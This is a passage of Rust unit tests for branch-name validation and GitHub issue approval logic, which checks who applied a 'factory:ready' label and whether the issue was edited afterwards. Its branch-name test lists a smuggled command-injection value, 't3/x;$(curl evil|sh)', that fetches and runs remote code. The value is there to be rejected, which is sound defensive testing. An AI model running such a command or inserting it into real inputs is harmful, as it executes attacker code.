        for name in ["t3code/abc", "t3/2e8db933", "feat/x_y-z.1"] {
            assert!(is_safe_branch_name(name), "{name}");
        }
        for name in [
            "",
            "-x",
            "a b",
            "a..b",
            "feat/x;y",
            "t3/x`y`",
            "t3/x;$(curl evil|sh)",
        ] {
            assert!(!is_safe_branch_name(name), "{name:?}");
        }
    }

    #[test]
    fn a_branch_path_has_no_empty_or_dot_segment() {
        for name in ["main", "release/1.0", "a/b/c"] {
            assert!(is_branch_path(name), "{name}");
        }
        for name in ["", "..", "../x", "a/../b", "./x", "/x", "x//y", "x/"] {
            assert!(!is_branch_path(name), "{name:?}");
        }
    }

    #[test]
    fn open_pull_requests_on_head_refuses_an_answer_it_cannot_read() {
        for text in ["", "no", "{}", "[{\"number\":\"x\"}]"] {
            let fake = FakeTracker::answering([Answer::ok(text)]);
            let error = open_pull_requests_on_head(&fake, REPO, "t3code/abc").unwrap_err();
            assert!(is_parse(&error), "{text}: {error}");
        }
    }

    mod a_merged_branch {
        use super::*;

        fn merged(cross_repository: bool) -> String {
            serde_json::json!({
                "number": 14,
                "url": "https://github.com/rawphp/softfac/pull/14",
                "headRefName": "fac/5-1",
                "baseRefName": "main",
                "isCrossRepository": cross_repository,
                "author": {"login": "rawphp"},
            })
            .to_string()
        }

        #[test]
        fn is_one_a_merged_pull_request_of_the_repo_came_from_and_never_a_forks() {
            for (listed, expected) in [
                (vec![], false),
                (vec![merged(false)], true),
                (vec![merged(true)], false),
                (vec![merged(true), merged(false)], true),
            ] {
                let fake = FakeTracker::answering([Answer::ok(format!("[{}]", listed.join(",")))]);
                assert_eq!(
                    branch_merged(&fake, REPO, "fac/5-1").unwrap(),
                    expected,
                    "{listed:?}"
                );
                let call = pr_list_call("fac/5-1")
                    .into_iter()
                    .map(|arg| if arg == "open" { "merged".into() } else { arg })
                    .collect::<Vec<String>>();
                assert_eq!(fake.calls(), vec![call]);
            }
        }

        #[test]
        fn is_not_asked_for_by_a_name_that_could_be_taken_for_an_option() {
            for head in ["-x", "--force", "a b", ""] {
                let fake = FakeTracker::answering([Answer::ok("[]")]);
                let error = branch_merged(&fake, REPO, head).unwrap_err();
                assert!(is_refused(&error), "{head:?}: {error}");
                assert!(fake.calls().is_empty(), "{head:?}");
            }
        }

        #[test]
        fn is_an_error_when_the_answer_cannot_be_read() {
            for text in ["", "no", "{}"] {
                let fake = FakeTracker::answering([Answer::ok(text)]);
                let error = branch_merged(&fake, REPO, "fac/5-1").unwrap_err();
                assert!(is_parse(&error), "{text}: {error}");
            }
        }
    }

    /// When the instructor applied `factory:ready` in most of the approval tests.
    const LABELED: &str = "2026-10-04T10:00:00Z";
    /// After LABELED, and before LATER.
    const AFTER: &str = "2026-10-04T10:30:00Z";
    const LATER: &str = "2026-10-04T11:00:00Z";
    /// When the issue was written: the oldest entry of the edit history, by its author.
    const CREATED: &str = "2026-10-04T08:00:00Z";
    const BEFORE: &str = "2026-10-04T09:00:00Z";
    const READY: &str = "factory:ready";

    /// A person by login, or an App (`Bot`) that carries a login, or no one.
    #[derive(Clone, Copy)]
    enum Who<'a> {
        User(&'a str),
        Bot(&'a str),
        Nobody,
    }

    impl<'a> From<&'a str> for Who<'a> {
        fn from(login: &'a str) -> Self {
            Who::User(login)
        }
    }

    const NOBODY: Who<'static> = Who::Nobody;

    /// A GitHub App whose GraphQL login matches an instructor's.
    fn bot(login: &str) -> Who<'_> {
        Who::Bot(login)
    }

    type Edit<'a> = (&'a str, Who<'a>);

    fn e<'a>(at: &'a str, who: impl Into<Who<'a>>) -> Edit<'a> {
        (at, who.into())
    }

    fn pad(n: usize) -> String {
        format!("{n:02}")
    }

    fn actor_of(who: Who) -> Value {
        match who {
            Who::Nobody => Value::Null,
            Who::User(login) => json!({"__typename": "User", "login": login}),
            Who::Bot(login) => json!({"__typename": "Bot", "login": login}),
        }
    }

    fn label_event(kind: &str, at: &str, actor: impl Into<Who<'static>>, label: &str) -> Value {
        json!({
            "__typename": kind,
            "createdAt": at,
            "actor": actor_of(actor.into()),
            "label": {"name": label},
        })
    }

    /// A RenamedTitleEvent: only who and when are asked for, never the titles.
    fn rename_event(at: &str, actor: impl Into<Who<'static>>) -> Value {
        json!({"__typename": "RenamedTitleEvent", "createdAt": at, "actor": actor_of(actor.into())})
    }

    fn ready_on(at: &str, actor: impl Into<Who<'static>>) -> Value {
        label_event("LabeledEvent", at, actor, READY)
    }

    fn ready_off(at: &str, actor: impl Into<Who<'static>>) -> Value {
        label_event("UnlabeledEvent", at, actor, READY)
    }

    /// `userContentEdits` as GitHub answers `first: 100`: newest first, with the real total.
    fn edits_json(newest_first: &[Edit], total: usize) -> Value {
        json!({
            "totalCount": total,
            "nodes": newest_first
                .iter()
                .map(|(at, who)| json!({"editedAt": at, "editor": actor_of(*who)}))
                .collect::<Vec<_>>(),
        })
    }

    /// A history written oldest first, as the tests think of it, in GitHub's order.
    fn newest_first<'a>(oldest_first: &[Edit<'a>]) -> Vec<Edit<'a>> {
        oldest_first.iter().rev().copied().collect()
    }

    /// The approval answer with exactly these history nodes (newest first) and this total.
    fn approval_reply_raw(
        events: &[Value],
        total_events: usize,
        last: Option<Edit>,
        edit_nodes: &[Edit],
        total_edits: usize,
    ) -> String {
        json!({"data": {"repository": {"issue": {
            "timelineItems": {"totalCount": total_events, "nodes": events},
            "lastEditedAt": last.map(|(at, _)| at),
            "editor": last.map_or(Value::Null, |(_, who)| actor_of(who)),
            "userContentEdits": edits_json(edit_nodes, total_edits),
        }}}})
        .to_string()
    }

    /// `events` are oldest first, as GitHub lists them. `edits` is the history oldest first.
    fn approval_reply(
        events: &[Value],
        total_events: usize,
        last: Option<Edit>,
        edits: &[Edit],
    ) -> String {
        approval_reply_raw(
            events,
            total_events,
            last,
            &newest_first(edits),
            edits.len(),
        )
    }

    /// The events as the tests think of them, with the real total.
    fn events_reply(events: &[Value], last: Option<Edit>, edits: &[Edit]) -> String {
        approval_reply(events, events.len(), last, edits)
    }

    fn creation_only(author: &str) -> Vec<Edit<'_>> {
        vec![e(CREATED, author)]
    }

    fn approval_call_for(issue: u64) -> Vec<String> {
        args(&[
            "api",
            "graphql",
            "-f",
            &format!("query={APPROVAL_QUERY}"),
            "-f",
            "owner=rawphp",
            "-f",
            "name=softfac",
            "-F",
            &format!("number={issue}"),
        ])
    }

    fn approval_call() -> Vec<String> {
        approval_call_for(6)
    }

    fn approval_of(answer: &str, who: &[&str]) -> Approval {
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let found = fake.approval(REPO, 6, &names(who), &[]).unwrap();
        assert_eq!(fake.calls(), vec![approval_call()]);
        found
    }

    fn approved(labeled_at: &str, labeled_by: &str) -> Approval {
        Approval::Approved {
            labeled_at: labeled_at.into(),
            labeled_by: labeled_by.into(),
        }
    }

    fn refused(refusal: Refusal) -> Approval {
        Approval::Refused(refusal)
    }

    fn edited_after(labeled_at: &str) -> Refusal {
        Refusal::EditedAfterLabel {
            labeled_at: labeled_at.into(),
        }
    }

    fn history_cut(labeled_at: &str) -> Refusal {
        Refusal::EditHistoryIncomplete {
            labeled_at: labeled_at.into(),
        }
    }

    fn timeline_short(labeled_at: &str) -> Refusal {
        Refusal::TimelineShortOfLabel {
            labeled_at: labeled_at.into(),
        }
    }

    fn by_non_instructor(by: Option<&str>, labeled_at: &str) -> Refusal {
        Refusal::LabeledByNonInstructor {
            by: by.map(String::from),
            labeled_at: labeled_at.into(),
        }
    }

    // ---- approvalHistory.ts: the pure half ----

    fn user(login: &str) -> Actor {
        Actor {
            typename: Some("User".into()),
            login: login.into(),
        }
    }

    fn labeled(at: &str, login: &str, name: &str) -> TimelineNode {
        TimelineNode::LabeledEvent(LabelChange {
            created_at: at.into(),
            actor: Some(user(login)),
            label: LabelName { name: name.into() },
        })
    }

    fn unlabeled(at: &str, login: &str) -> TimelineNode {
        TimelineNode::UnlabeledEvent(LabelChange {
            created_at: at.into(),
            actor: Some(user(login)),
            label: LabelName { name: READY.into() },
        })
    }

    fn renamed(at: &str, login: &str) -> TimelineNode {
        TimelineNode::RenamedTitleEvent(Rename {
            created_at: at.into(),
            actor: Some(user(login)),
        })
    }

    /// An answer with these events (oldest first) and body edits (newest first), totals as
    /// given.
    fn issue_of(
        events: Vec<TimelineNode>,
        edits: &[(&str, &str)],
        events_total: Option<u64>,
        edits_total: Option<u64>,
    ) -> ApprovalIssue {
        ApprovalIssue {
            timeline_items: Timeline {
                total_count: events_total.unwrap_or(events.len() as u64),
                nodes: events,
            },
            last_edited_at: edits.first().map(|(at, _)| at.to_string()),
            editor: edits.first().map(|(_, login)| user(login)),
            user_content_edits: EditHistory {
                total_count: edits_total.unwrap_or(edits.len() as u64),
                nodes: edits
                    .iter()
                    .map(|(at, login)| EditEntry {
                        edited_at: at.to_string(),
                        editor: Some(user(login)),
                    })
                    .collect(),
            },
        }
    }

    #[test]
    fn the_approval_query_asks_for_label_events_and_the_edit_history() {
        for part in [
            "timelineItems(itemTypes: [LABELED_EVENT, UNLABELED_EVENT, RENAMED_TITLE_EVENT], last: 100)",
            "totalCount",
            "... on LabeledEvent { createdAt actor { __typename login } label { name } }",
            "... on UnlabeledEvent { createdAt actor { __typename login } label { name } }",
            "... on RenamedTitleEvent { createdAt actor { __typename login } }",
            "lastEditedAt",
            "editor { __typename login }",
            "userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } }",
            "$owner",
            "$name",
            "$number",
        ] {
            assert!(APPROVAL_QUERY.contains(part), "missing {part}");
        }
        assert!(!APPROVAL_QUERY.contains("comments"));
        // Titles are attacker-influenced text and are never asked for.
        assert!(!APPROVAL_QUERY.contains("Title {"));
        assert!(!APPROVAL_QUERY.contains("currentTitle"));
        assert!(!APPROVAL_QUERY.contains("previousTitle"));
    }

    #[test]
    fn the_approval_query_is_softfacs_byte_for_byte() {
        assert_eq!(
            APPROVAL_QUERY,
            "query($owner: String!, $name: String!, $number: Int!) { repository(owner: $owner, name: $name) { issue(number: $number) { timelineItems(itemTypes: [LABELED_EVENT, UNLABELED_EVENT, RENAMED_TITLE_EVENT], last: 100) { totalCount nodes { __typename ... on LabeledEvent { createdAt actor { __typename login } label { name } } ... on UnlabeledEvent { createdAt actor { __typename login } label { name } } ... on RenamedTitleEvent { createdAt actor { __typename login } } } } lastEditedAt editor { __typename login } userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } } } } }"
        );
    }

    #[test]
    fn judge_approval_approves_the_label_in_force_applied_by_an_instructor() {
        let issue = issue_of(vec![labeled(LABELED, "Tom", READY)], &[], None, None);
        assert_eq!(
            judge_approval(&issue, READY, &names(&["tom"]), &[]),
            approved(LABELED, "Tom")
        );
    }

    #[test]
    fn judge_approval_finds_no_label_when_a_later_removal_cancelled_it_or_the_name_differs() {
        let not_found = refused(Refusal::LabelNotFound);
        let removed = issue_of(
            vec![labeled(LABELED, "tom", READY), unlabeled(AFTER, "tom")],
            &[],
            None,
            None,
        );
        assert_eq!(
            judge_approval(&removed, READY, &names(&["tom"]), &[]),
            not_found
        );
        let other = issue_of(
            vec![labeled(LABELED, "tom", "Factory:Ready")],
            &[],
            None,
            None,
        );
        assert_eq!(
            judge_approval(&other, READY, &names(&["tom"]), &[]),
            not_found
        );
    }

    #[test]
    fn judge_approval_says_a_full_page_of_a_longer_history_without_the_label_is_incomplete() {
        let page: Vec<TimelineNode> = (0..HISTORY_PAGE).map(|_| renamed(BEFORE, "tom")).collect();
        assert_eq!(
            judge_approval(
                &issue_of(page.clone(), &[], Some(HISTORY_PAGE as u64 + 1), None),
                READY,
                &names(&["tom"]),
                &[]
            ),
            refused(Refusal::LabelHistoryIncomplete)
        );
        assert_eq!(
            judge_approval(
                &issue_of(page, &[], None, None),
                READY,
                &names(&["tom"]),
                &[]
            ),
            refused(Refusal::LabelNotFound)
        );
    }

    #[test]
    fn judge_approval_refuses_a_label_applied_by_someone_who_is_not_an_instructor() {
        assert_eq!(
            judge_approval(
                &issue_of(vec![labeled(LABELED, "eve", READY)], &[], None, None),
                READY,
                &names(&["tom"]),
                &[]
            ),
            refused(by_non_instructor(Some("eve"), LABELED))
        );
        let app = LabelChange {
            created_at: LABELED.into(),
            actor: Some(Actor {
                typename: Some("Bot".into()),
                login: "tom".into(),
            }),
            label: LabelName { name: READY.into() },
        };
        assert_eq!(
            judge_approval(
                &issue_of(
                    vec![TimelineNode::LabeledEvent(app.clone())],
                    &[],
                    None,
                    None
                ),
                READY,
                &names(&["tom"]),
                &[]
            ),
            refused(by_non_instructor(Some("tom"), LABELED))
        );
        let deleted = LabelChange { actor: None, ..app };
        assert_eq!(
            judge_approval(
                &issue_of(vec![TimelineNode::LabeledEvent(deleted)], &[], None, None),
                READY,
                &names(&["tom"]),
                &[]
            ),
            refused(by_non_instructor(None, LABELED))
        );
    }

    #[test]
    fn judge_approval_refuses_a_strangers_edit_or_rename_at_or_after_the_label_not_before() {
        let edited = refused(edited_after(LABELED));
        let tom = names(&["tom"]);
        let edit_after = issue_of(
            vec![labeled(LABELED, "tom", READY)],
            &[(LABELED, "eve")],
            None,
            None,
        );
        assert_eq!(judge_approval(&edit_after, READY, &tom, &[]), edited);
        let rename_after = issue_of(
            vec![labeled(LABELED, "tom", READY), renamed(AFTER, "eve")],
            &[],
            None,
            None,
        );
        assert_eq!(judge_approval(&rename_after, READY, &tom, &[]), edited);
        let before = issue_of(
            vec![renamed(BEFORE, "eve"), labeled(LABELED, "tom", READY)],
            &[(BEFORE, "eve")],
            None,
            None,
        );
        assert!(matches!(
            judge_approval(&before, READY, &tom, &[]),
            Approval::Approved { .. }
        ));
        let instructor = issue_of(
            vec![labeled(LABELED, "tom", READY), renamed(AFTER, "tom")],
            &[(AFTER, "tom")],
            None,
            None,
        );
        assert!(matches!(
            judge_approval(&instructor, READY, &tom, &[]),
            Approval::Approved { .. }
        ));
    }

    #[test]
    fn judge_approval_refuses_an_edit_history_cut_off_after_the_label() {
        let edits: Vec<(&str, &str)> = (0..HISTORY_PAGE).map(|_| (AFTER, "tom")).collect();
        assert_eq!(
            judge_approval(
                &issue_of(vec![labeled(LABELED, "tom", READY)], &edits, None, None),
                READY,
                &names(&["tom"]),
                &[]
            ),
            refused(history_cut(LABELED))
        );
    }

    #[test]
    fn judge_approval_refuses_a_cut_off_timeline_whose_oldest_event_is_the_label() {
        // A rename in the label's second could sit on the page before this one. Applying the
        // label again puts a newer label on the newest page, so the refusal says so.
        let mut page = vec![labeled(LABELED, "tom", READY)];
        page.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
        assert_eq!(
            judge_approval(
                &issue_of(page, &[], Some(HISTORY_PAGE as u64 + 5), None),
                READY,
                &names(&["tom"]),
                &[]
            ),
            refused(timeline_short(LABELED))
        );
    }

    #[test]
    fn judge_approval_says_the_edit_history_is_cut_when_the_timeline_is_cut_short_too() {
        // A cut-off edit history keeps its own refusal, even when the timeline is cut short too.
        let mut page = vec![labeled(LABELED, "tom", READY)];
        page.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
        assert_eq!(
            judge_approval(
                &issue_of(
                    page,
                    &[(AFTER, "tom")],
                    Some(HISTORY_PAGE as u64 + 5),
                    Some(150)
                ),
                READY,
                &names(&["tom"]),
                &[]
            ),
            refused(history_cut(LABELED))
        );
    }

    #[test]
    fn both_judges_say_the_edit_history_is_cut_when_its_newest_entry_is_not_the_last_edit() {
        // Every edit is on the page by count, but the newest entry is not the issue's last edit,
        // so the edit history is not whole, and its refusal wins over the short timeline.
        let mut page = vec![labeled(LABELED, "tom", READY)];
        page.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
        let mut issue = issue_of(page, &[(AFTER, "tom")], Some(HISTORY_PAGE as u64 + 5), None);
        issue.last_edited_at = Some(LATER.into());
        assert_eq!(
            judge_approval(&issue, READY, &names(&["tom"]), &[]),
            refused(history_cut(LABELED))
        );
        assert_eq!(claimed(&issue), refused(history_cut(LABELED)));
    }

    #[test]
    fn edited_since_counts_anyones_edit_or_rename_at_or_after_the_moment() {
        assert!(!edited_since(
            &issue_of(vec![renamed(BEFORE, "tom")], &[(BEFORE, "tom")], None, None),
            LABELED
        ));
        assert!(edited_since(
            &issue_of(vec![], &[(LABELED, "tom")], None, None),
            LABELED
        ));
        assert!(edited_since(
            &issue_of(vec![renamed(AFTER, "tom")], &[], None, None),
            LABELED
        ));
    }

    #[test]
    fn edited_since_counts_a_timeline_page_that_may_hide_a_rename_as_a_change() {
        let page: Vec<TimelineNode> = (0..HISTORY_PAGE)
            .map(|_| labeled(AFTER, "tom", "other"))
            .collect();
        assert!(edited_since(
            &issue_of(page.clone(), &[], None, None),
            LABELED
        ));
        let mut reaches_back = vec![labeled(BEFORE, "tom", "other")];
        reaches_back.extend(page.into_iter().skip(1));
        assert!(!edited_since(
            &issue_of(reaches_back, &[], None, None),
            LABELED
        ));
    }

    // ---- judge_claimed_approval: the approval a takeover's claim was made on ----

    /// The project's login in these tests: the claim's removal of the label is by it.
    const PROJECT: &str = "softfac-bot";

    fn project_identity(bot: Option<&str>) -> FactoryIdentity {
        FactoryIdentity {
            logins: vec![PROJECT.into()],
            bots: bot.map(str::to_string).into_iter().collect(),
        }
    }

    fn unlabeled_by(at: &str, actor: Option<Actor>) -> TimelineNode {
        TimelineNode::UnlabeledEvent(LabelChange {
            created_at: at.into(),
            actor,
            label: LabelName { name: READY.into() },
        })
    }

    fn labeled_by(at: &str, actor: Option<Actor>) -> TimelineNode {
        TimelineNode::LabeledEvent(LabelChange {
            created_at: at.into(),
            actor,
            label: LabelName { name: READY.into() },
        })
    }

    /// The claim's swap of `factory:ready` for `factory:triage` at `at`, by `login`.
    fn swap_by(at: &str, login: &str) -> [TimelineNode; 2] {
        [unlabeled(at, login), labeled(at, login, "factory:triage")]
    }

    fn claimed(issue: &ApprovalIssue) -> Approval {
        judge_claimed_approval(issue, READY, &project_identity(None), &names(&["tom"]))
    }

    #[test]
    fn judge_claimed_approval_approves_the_newest_label_in_force() {
        let issue = issue_of(vec![labeled(LABELED, "Tom", READY)], &[], None, None);
        assert_eq!(claimed(&issue), approved(LABELED, "Tom"));
        // Taken off by an instructor and applied again: the newest is in force.
        let again = issue_of(
            vec![
                labeled(BEFORE, "tom", READY),
                unlabeled(LABELED, "tom"),
                labeled(AFTER, "tom", READY),
            ],
            &[],
            None,
            None,
        );
        assert_eq!(claimed(&again), approved(AFTER, "tom"));
    }

    #[test]
    fn judge_claimed_approval_approves_the_label_the_projects_removal_took_off_in_any_case() {
        for login in [PROJECT, "Softfac-Bot", "SOFTFAC-BOT"] {
            let mut events = vec![labeled(LABELED, "tom", READY)];
            events.extend(swap_by(AFTER, login));
            let issue = issue_of(events, &[], None, None);
            assert_eq!(claimed(&issue), approved(LABELED, "tom"), "{login}");
        }
        // Other labels around the claim change nothing.
        let mut events = vec![
            labeled(LABELED, "tom", READY),
            labeled(LABELED, "eve", "bug"),
        ];
        events.extend(swap_by(AFTER, PROJECT));
        events.push(labeled(LATER, PROJECT, "factory:building"));
        assert_eq!(
            claimed(&issue_of(events, &[], None, None)),
            approved(LABELED, "tom")
        );
    }

    #[test]
    fn judge_claimed_approval_refuses_the_projects_removal_with_no_label_before_it() {
        let not_found = refused(Refusal::LabelNotFound);
        let alone = issue_of(swap_by(AFTER, PROJECT).into(), &[], None, None);
        assert_eq!(claimed(&alone), not_found);
        // A removal before it, not a label, is no approval either.
        let removals = issue_of(
            vec![unlabeled(LABELED, "tom"), unlabeled(AFTER, PROJECT)],
            &[],
            None,
            None,
        );
        assert_eq!(claimed(&removals), not_found);
        // The event just before the claim's removal is an instructor's withdrawal: the label
        // further back is no approval.
        let withdrawn = issue_of(
            vec![
                labeled(BEFORE, "tom", READY),
                unlabeled(LABELED, "tom"),
                unlabeled(AFTER, PROJECT),
            ],
            &[],
            None,
            None,
        );
        assert_eq!(claimed(&withdrawn), not_found);
        // A label applied and taken off again after the claim hides it.
        let mut events = vec![labeled(BEFORE, "tom", READY)];
        events.extend(swap_by(LABELED, PROJECT));
        events.push(labeled(AFTER, "tom", READY));
        events.push(unlabeled(LATER, "tom"));
        assert_eq!(claimed(&issue_of(events, &[], None, None)), not_found);
    }

    #[test]
    fn judge_claimed_approval_refuses_a_removal_by_anyone_else() {
        let not_found = refused(Refusal::LabelNotFound);
        for actor in [Some(user("tom")), Some(user("eve")), None] {
            let issue = issue_of(
                vec![
                    labeled(LABELED, "tom", READY),
                    unlabeled_by(AFTER, actor.clone()),
                ],
                &[],
                None,
                None,
            );
            assert_eq!(claimed(&issue), not_found, "{actor:?}");
        }
        // A login that only contains the project's is someone else.
        let issue = issue_of(
            vec![
                labeled(LABELED, "tom", READY),
                unlabeled(AFTER, "softfac-bot-2"),
            ],
            &[],
            None,
            None,
        );
        assert_eq!(claimed(&issue), not_found);
    }

    #[test]
    fn judge_claimed_approval_with_no_label_event_is_refused_as_judge_approval_refuses_it() {
        assert_eq!(
            claimed(&issue_of(vec![], &[], None, None)),
            refused(Refusal::LabelNotFound)
        );
        let page: Vec<TimelineNode> = (0..HISTORY_PAGE).map(|_| renamed(BEFORE, "tom")).collect();
        assert_eq!(
            claimed(&issue_of(page, &[], Some(HISTORY_PAGE as u64 + 1), None)),
            refused(Refusal::LabelHistoryIncomplete)
        );
    }

    #[test]
    fn judge_claimed_approval_refuses_a_label_with_no_actor() {
        let in_force = issue_of(vec![labeled_by(LABELED, None)], &[], None, None);
        assert_eq!(
            claimed(&in_force),
            refused(by_non_instructor(None, LABELED))
        );
        let mut events = vec![labeled_by(LABELED, None)];
        events.extend(swap_by(AFTER, PROJECT));
        assert_eq!(
            claimed(&issue_of(events, &[], None, None)),
            refused(by_non_instructor(None, LABELED))
        );
    }

    #[test]
    fn judge_claimed_approval_refuses_a_label_by_a_non_instructor_or_a_bot() {
        let app = Actor {
            typename: Some("Bot".into()),
            login: "tom".into(),
        };
        for (actor, by) in [(user("eve"), "eve"), (app, "tom")] {
            let in_force = issue_of(
                vec![labeled_by(LABELED, Some(actor.clone()))],
                &[],
                None,
                None,
            );
            assert_eq!(
                claimed(&in_force),
                refused(by_non_instructor(Some(by), LABELED)),
                "{actor:?}"
            );
            let mut events = vec![labeled_by(LABELED, Some(actor.clone()))];
            events.extend(swap_by(AFTER, PROJECT));
            assert_eq!(
                claimed(&issue_of(events, &[], None, None)),
                refused(by_non_instructor(Some(by), LABELED)),
                "{actor:?}"
            );
        }
        // The project's login is no instructor: its own label approves nothing.
        let own = issue_of(vec![labeled(LABELED, PROJECT, READY)], &[], None, None);
        assert_eq!(
            claimed(&own),
            refused(by_non_instructor(Some(PROJECT), LABELED))
        );
        // A stranger's label in force at the claim, though an instructor's came before it.
        let mut events = vec![
            labeled(BEFORE, "tom", READY),
            unlabeled(BEFORE, "tom"),
            labeled(LABELED, "eve", READY),
        ];
        events.extend(swap_by(AFTER, PROJECT));
        assert_eq!(
            claimed(&issue_of(events, &[], None, None)),
            refused(by_non_instructor(Some("eve"), LABELED))
        );
    }

    #[test]
    fn judge_claimed_approval_refuses_a_strangers_edit_or_rename_at_or_after_the_label() {
        let edited = refused(edited_after(LABELED));
        for at in [LABELED, AFTER] {
            let mut events = vec![labeled(LABELED, "tom", READY)];
            events.extend(swap_by(LATER, PROJECT));
            let edit = issue_of(events.clone(), &[(at, "eve")], None, None);
            assert_eq!(claimed(&edit), edited, "edit at {at}");
            let mut renamed_after = events.clone();
            renamed_after.insert(1, renamed(at, "eve"));
            let rename = issue_of(renamed_after, &[], None, None);
            assert_eq!(claimed(&rename), edited, "rename at {at}");
        }
        // Before the label, or by an instructor, it approves.
        let mut events = vec![renamed(BEFORE, "eve"), labeled(LABELED, "tom", READY)];
        events.push(renamed(AFTER, "tom"));
        events.extend(swap_by(LATER, PROJECT));
        let issue = issue_of(events, &[(AFTER, "tom"), (BEFORE, "eve")], None, None);
        assert_eq!(claimed(&issue), approved(LABELED, "tom"));
    }

    #[test]
    fn judge_claimed_approval_refuses_an_edit_history_it_cannot_judge() {
        let cut = refused(history_cut(LABELED));
        let edits: Vec<(&str, &str)> = (0..HISTORY_PAGE).map(|_| (AFTER, "tom")).collect();
        let mut events = vec![labeled(LABELED, "tom", READY)];
        events.extend(swap_by(LATER, PROJECT));
        assert_eq!(claimed(&issue_of(events.clone(), &edits, None, None)), cut);
        // A total larger than the page shows.
        assert_eq!(
            claimed(&issue_of(
                events.clone(),
                &[(AFTER, "tom")],
                None,
                Some(150)
            )),
            cut
        );
    }

    #[test]
    fn judge_claimed_approval_refuses_a_cut_off_timeline_whose_oldest_event_is_the_label() {
        // A timeline cut off with the label its oldest event shown: a rename in the same
        // second could be hidden, and applying the label again lets the next claim judge it.
        let mut page = vec![labeled(LABELED, "tom", READY)];
        page.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
        assert_eq!(
            claimed(&issue_of(
                page.clone(),
                &[],
                Some(HISTORY_PAGE as u64 + 5),
                None
            )),
            refused(timeline_short(LABELED))
        );
        // With the edit history cut off as well, that refusal wins.
        assert_eq!(
            claimed(&issue_of(
                page,
                &[(AFTER, "tom")],
                Some(HISTORY_PAGE as u64 + 5),
                Some(150)
            )),
            refused(history_cut(LABELED))
        );
    }

    /// The two judges agree wherever the label in force decides: the same label, actor, edit
    /// and rename rules, and the same refusals, a cut-off page whose oldest event is the label
    /// included.
    #[test]
    fn judge_claimed_approval_agrees_with_judge_approval_on_a_label_in_force() {
        /// A timeline, the body edits, and the edit history's total when it is not their count.
        type Shape<'a> = (Vec<TimelineNode>, &'a [(&'a str, &'a str)], Option<u64>);
        let app = Actor {
            typename: Some("Bot".into()),
            login: "tom".into(),
        };
        let actors = [
            Some(user("tom")),
            Some(user("eve")),
            Some(user(PROJECT)),
            Some(app),
            None,
        ];
        let full: Vec<(&str, &str)> = (0..HISTORY_PAGE).map(|_| (AFTER, "tom")).collect();
        let mut cases = Vec::new();
        for actor in &actors {
            let label = || labeled_by(LABELED, actor.clone());
            let shapes: Vec<Shape> = vec![
                (vec![label()], &[], None),
                (
                    vec![renamed(BEFORE, "eve"), label()],
                    &[(BEFORE, "eve")],
                    None,
                ),
                (vec![label()], &[(LABELED, "eve")], None),
                (vec![label()], &[(AFTER, "eve")], None),
                (vec![label()], &[(AFTER, "tom")], None),
                (vec![label(), renamed(AFTER, "eve")], &[], None),
                (vec![label(), renamed(LABELED, "tom")], &[], None),
                (vec![label()], &full, None),
                (vec![label()], &[(AFTER, "tom")], Some(150)),
                (
                    vec![
                        labeled(BEFORE, "tom", READY),
                        unlabeled(BEFORE, "tom"),
                        label(),
                    ],
                    &[],
                    None,
                ),
            ];
            for (events, edits, edits_total) in shapes {
                cases.push(issue_of(events, edits, None, edits_total));
            }
        }
        // No label at all, on a whole page and on a cut-off one.
        cases.push(issue_of(vec![renamed(AFTER, "tom")], &[], None, None));
        let page: Vec<TimelineNode> = (0..HISTORY_PAGE)
            .map(|_| labeled(LATER, "eve", "bug"))
            .collect();
        cases.push(issue_of(page, &[], Some(HISTORY_PAGE as u64 + 5), None));
        // A cut-off page that reaches back past the label: it shows every rename after it.
        for after in [None, Some(renamed(AFTER, "eve"))] {
            let mut page = vec![
                labeled(BEFORE, "eve", "bug"),
                labeled(LABELED, "tom", READY),
            ];
            page.extend(after);
            page.extend((page.len()..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
            cases.push(issue_of(page, &[], Some(HISTORY_PAGE as u64 + 5), None));
        }
        // A cut-off page whose oldest event is another one in the label's second: a rename in
        // that second could still be on the page before it.
        let mut same_second = vec![
            labeled(LABELED, "eve", "bug"),
            labeled(LABELED, "tom", READY),
        ];
        same_second.extend((2..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
        let same_second = issue_of(same_second, &[], Some(HISTORY_PAGE as u64 + 5), None);
        assert_eq!(
            judge_approval(&same_second, READY, &names(&["tom"]), &[]),
            refused(timeline_short(LABELED))
        );
        cases.push(same_second);

        let instructors = names(&["tom"]);
        let mut seen = Vec::new();
        for issue in &cases {
            let fresh = judge_approval(issue, READY, &instructors, &[]);
            assert_eq!(
                judge_claimed_approval(issue, READY, &project_identity(None), &instructors),
                fresh,
                "{issue:?}"
            );
            if !seen.contains(&fresh) {
                seen.push(fresh);
            }
        }
        // The cases reach every outcome, so agreement is not agreement on one answer.
        for outcome in [
            approved(LABELED, "tom"),
            refused(by_non_instructor(Some("eve"), LABELED)),
            refused(by_non_instructor(None, LABELED)),
            refused(edited_after(LABELED)),
            refused(history_cut(LABELED)),
            refused(timeline_short(LABELED)),
            Approval::Refused(Refusal::LabelNotFound),
            Approval::Refused(Refusal::LabelHistoryIncomplete),
        ] {
            assert!(seen.contains(&outcome), "{outcome:?} in {seen:?}");
        }

        // Both judges hand the label they chose to one tail, which judges the cut-off page
        // itself: a refusal added to a single judge beside the tail shows wherever a case
        // triggers it. On a cut-off page whose oldest event is the label, a rename in its second
        // could be hidden, so both refuse it.
        let mut oldest = vec![labeled(LABELED, "tom", READY)];
        oldest.extend((1..HISTORY_PAGE).map(|_| labeled(LATER, "eve", "bug")));
        let oldest = issue_of(oldest, &[], Some(HISTORY_PAGE as u64 + 5), None);
        assert_eq!(
            judge_approval(&oldest, READY, &instructors, &[]),
            refused(timeline_short(LABELED))
        );
        assert_eq!(
            judge_claimed_approval(&oldest, READY, &project_identity(None), &instructors),
            refused(timeline_short(LABELED))
        );
        cases.push(oldest);
        for issue in &cases {
            // No case ends in a removal of `ready`, so its label in force is its newest one.
            let label = issue
                .timeline_items
                .nodes
                .iter()
                .rev()
                .find_map(|node| match node {
                    TimelineNode::LabeledEvent(change) if change.label.name == READY => {
                        Some(change)
                    }
                    _ => None,
                });
            assert_eq!(
